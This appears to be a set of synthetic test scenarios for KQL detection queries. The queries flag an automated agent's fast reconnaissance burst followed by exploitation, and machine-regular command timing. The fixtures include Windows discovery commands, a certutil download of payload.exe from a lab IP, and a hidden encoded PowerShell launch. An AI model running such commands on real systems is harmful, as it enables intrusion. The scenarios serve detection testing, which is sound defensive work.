# KQL Correlation Query Test Scenarios

ALL DATA IS SYNTHETIC. These scenarios describe expected inputs and outputs
for the two time-window correlation queries.

## Test: correlation_recon_then_exploit.kql

### Should Match

**Scenario 1: Agent recon burst followed by certutil download in 90 seconds**

Stage 1 events (within 30s, same ParentProcessId 3344):
| Timestamp | FileName | ProcessCommandLine |
|---|---|---|
| 2024-11-15T10:00:00.100Z | whoami.exe | whoami /all |
| 2024-11-15T10:00:00.400Z | ipconfig.exe | ipconfig /all |
| 2024-11-15T10:00:00.700Z | systeminfo.exe | systeminfo |
| 2024-11-15T10:00:01.000Z | net.exe | net user |
| 2024-11-15T10:00:01.300Z | tasklist.exe | tasklist /v |

Stage 2 event (90 seconds later, same DeviceName and AccountName):
| Timestamp | FileName | ProcessCommandLine |
|---|---|---|
| 2024-11-15T10:01:31.000Z | certutil.exe | certutil -urlcache -split -f http://10.0.2.100/payload.exe |

Expected output: ReconToExploitSeconds = 90, SuspiciousSpeed = true

**Scenario 2: Agent recon followed by encoded PowerShell in 45 seconds**

Stage 1 events (within 30s, same ParentProcessId 5500):
| Timestamp | FileName | ProcessCommandLine |
|---|---|---|
| 2024-11-15T11:00:00.000Z | whoami.exe | whoami |
| 2024-11-15T11:00:00.300Z | hostname.exe | hostname |
| 2024-11-15T11:00:00.600Z | ipconfig.exe | ipconfig |
| 2024-11-15T11:00:00.900Z | netstat.exe | netstat -ano |

Stage 2 event (45 seconds later):
| Timestamp | FileName | ProcessCommandLine |
|---|---|---|
| 2024-11-15T11:00:45.000Z | powershell.exe | powershell -nop -w hidden -enc JABX... |

Expected output: ReconToExploitSeconds = 44, SuspiciousSpeed = true

### Should NOT Match

**Scenario 3: Recon only, no exploitation follows**

Stage 1 events (4 discovery commands in 20s) but no stage 2 events within
the 5-minute follow window.

**Scenario 4: Exploitation without prior recon burst**

A certutil.exe invocation at 2024-11-15T12:00:00Z with no preceding
discovery burst from the same device/user within the lookback window.

**Scenario 5: Recon and exploitation 30 minutes apart**

Stage 1 at 10:00:00, stage 2 at 10:30:00. The 5-minute ExploitFollowWindow
excludes this pair.

---

## Test: correlation_command_cadence_anomaly.kql

### Should Match

**Scenario 1: 10 commands with sub-200ms standard deviation**

| Timestamp | FileName | ProcessCommandLine | ParentPid |
|---|---|---|---|
| 2024-11-15T10:00:00.000Z | whoami.exe | whoami | 3344 |
| 2024-11-15T10:00:00.350Z | ipconfig.exe | ipconfig /all | 3344 |
| 2024-11-15T10:00:00.700Z | systeminfo.exe | systeminfo | 3344 |
| 2024-11-15T10:00:01.050Z | net.exe | net user | 3344 |
| 2024-11-15T10:00:01.400Z | hostname.exe | hostname | 3344 |
| 2024-11-15T10:00:01.750Z | tasklist.exe | tasklist /v | 3344 |
| 2024-11-15T10:00:02.100Z | netstat.exe | netstat -ano | 3344 |
| 2024-11-15T10:00:02.450Z | arp.exe | arp -a | 3344 |
| 2024-11-15T10:00:02.800Z | route.exe | route print | 3344 |
| 2024-11-15T10:00:03.150Z | nslookup.exe | nslookup lab-dc01 | 3344 |

Expected: AvgIntervalMs ~ 350, StdDevIntervalMs ~ 0 (perfectly regular),
CadenceScore = "very_high_regularity"

### Should NOT Match

**Scenario 2: 10 commands with high variance (human operator)**

| Timestamp | FileName | ProcessCommandLine | ParentPid |
|---|---|---|---|
| 2024-11-15T11:00:00.000Z | whoami.exe | whoami | 7000 |
| 2024-11-15T11:00:08.200Z | ipconfig.exe | ipconfig | 7000 |
| 2024-11-15T11:00:22.500Z | systeminfo.exe | systeminfo | 7000 |
| 2024-11-15T11:00:28.100Z | net.exe | net user | 7000 |
| 2024-11-15T11:00:45.300Z | hostname.exe | hostname | 7000 |
| 2024-11-15T11:01:02.900Z | tasklist.exe | tasklist /v | 7000 |
| 2024-11-15T11:01:04.100Z | netstat.exe | netstat -ano | 7000 |
| 2024-11-15T11:01:35.800Z | arp.exe | arp -a | 7000 |
| 2024-11-15T11:02:10.400Z | route.exe | route print | 7000 |
| 2024-11-15T11:02:48.000Z | nslookup.exe | nslookup lab-dc01 | 7000 |

Expected: StdDevIntervalMs > 5000ms, CadenceScore = "human_like"

**Scenario 3: Only 4 commands (below MinCommands threshold of 8)**

Four commands with regular timing should not match because the sample
is too small to draw conclusions.
